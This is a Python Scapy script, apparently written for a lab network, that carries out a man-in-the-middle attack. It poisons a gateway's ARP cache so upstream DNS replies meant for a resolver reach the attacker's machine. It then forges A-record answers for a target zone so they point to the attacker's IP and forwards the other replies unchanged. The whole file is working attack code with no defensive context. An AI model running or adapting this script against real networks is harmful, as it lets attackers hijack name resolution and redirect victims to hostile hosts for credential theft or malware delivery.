import argparse
import sys
from time import sleep

from scapy.all import (
    AsyncSniffer,
    conf,
    DNS,
    DNSRR,
    Ether,
    IP,
    UDP,
    get_if_hwaddr,
    sendp,
)

from arp_poisoner import ArpPoisoner


ATTACKER_IP = "10.10.10.2"
GATEWAY_IP = "10.10.10.4"
RESOLVER_IP = "10.10.10.5"
UPSTREAM_DNS_IP = "10.10.11.5"
ZONE_SUFFIX = ".lab.test."
DNS_TYPE_NAMES = {1: "A", 28: "AAAA"}


def question_name(dns):
    if dns.qd is None or not dns.qd.qname:
        return ""
    value = dns.qd.qname
    if isinstance(value, bytes):
        value = value.decode("ascii", errors="ignore")
    return value.lower().rstrip(".") + "."


def make_spoofed_answer(original_dns):
    """Build a simple A response from the captured query details."""
    if (
        original_dns.qd is None
        or original_dns.qd.qtype != 1
        or original_dns.rcode != 0
        or not original_dns.ancount
    ):
        return None

    answer = DNSRR(
        rrname=original_dns.qd.qname,
        type="A",
        rclass="IN",
        ttl=60,
        rdata=ATTACKER_IP,
    )
    return DNS(
        id=original_dns.id,
        qr=1,
        opcode=original_dns.opcode,
        aa=original_dns.aa,
        tc=0,
        rd=original_dns.rd,
        ra=original_dns.ra,
        z=0,
        ad=0,
        cd=original_dns.cd,
        rcode=0,
        qd=original_dns.qd.copy(),
        an=answer,
        ancount=1,
        ns=None,
        nscount=0,
        ar=original_dns.ar.copy() if original_dns.ar else None,
        arcount=original_dns.arcount,
    )


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--iface", help="network interface (defaults to Scapy's conf.iface)")
    args = parser.parse_args()

    iface = args.iface or conf.iface
    attacker_mac = get_if_hwaddr(iface)
    poisoner = ArpPoisoner(iface)
    sniffer = None
    poison_started = False

    # Resolve the DNS resolver's MAC before poisoning.
    resolver_mac = poisoner._resolve_mac(RESOLVER_IP)
    if not resolver_mac:
        raise RuntimeError(f"Could not resolve resolver MAC for {RESOLVER_IP}")

    filter = (
        f"ether dst {attacker_mac} and udp and src host {UPSTREAM_DNS_IP} "
        f"and dst host {RESOLVER_IP} and src port 53"
    )

    def handle_packet(packet):
        if not (IP in packet and UDP in packet and DNS in packet):
            return
        if packet[DNS].qr != 1:
            return

        qname = question_name(packet[DNS])
        if not qname.endswith(ZONE_SUFFIX):
            return

        original_dns = packet[DNS]
        qtype = original_dns.qd.qtype if original_dns.qd is not None else None
        qtype_name = DNS_TYPE_NAMES.get(qtype, str(qtype))
        spoofed_dns = None
        if qname.endswith(ZONE_SUFFIX):
            spoofed_dns = make_spoofed_answer(original_dns)
        was_spoofed = spoofed_dns is not None

        # Forward other replies ourselves because IP forwarding is disabled.
        # This includes AAAA queries and DNS errors that should reach resolver.
        if not was_spoofed:
            spoofed_dns = DNS(bytes(original_dns))
            print(
                f"Forwarding unmodified DNS reply for {qname} "
                f"(type={qtype_name}, rcode={original_dns.rcode})",
                flush=True,
            )

        # Preserve the upstream IP and UDP endpoints so the resolver accepts it.
        forged = (
            Ether(src=attacker_mac, dst=resolver_mac)
            / IP(src=packet[IP].src, dst=packet[IP].dst)
            / UDP(sport=packet[UDP].sport, dport=packet[UDP].dport)
            / spoofed_dns
        )
        sendp(forged, iface=iface, verbose=0)
        if was_spoofed:
            print(f"Replied to resolver for {qname} with {ATTACKER_IP}", flush=True)

    try:
        sniffer = AsyncSniffer(
            iface=iface,
            filter=filter,
            prn=handle_packet,
            store=False,
        )
        sniffer.start()

        # Poison gateway's ARP cache.
        poisoner.start_one_way(
            poisoned_ip=RESOLVER_IP,
            recipient_ip=GATEWAY_IP,
            interval=5,
        )
        poison_started = True

        print(f"Interface: {iface} ({attacker_mac})", flush=True)
        print(f"Poisoning gateway {GATEWAY_IP} for resolver {RESOLVER_IP}", flush=True)
        print(f"Watching upstream DNS replies. A answers become {ATTACKER_IP}", flush=True)
        print("Press Ctrl+C to stop.", flush=True)
        while True:
            sleep(1)

    except KeyboardInterrupt:
        print("Stopping DNS spoofing...", flush=True)
    finally:
        if sniffer is not None and sniffer.running:
            sniffer.stop()
        if poison_started:
            poisoner.stop()
            print("Gateway ARP entry restored.", flush=True)


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:
        print(f"DNS spoofing failed: {exc}", file=sys.stderr)
        sys.exit(1)
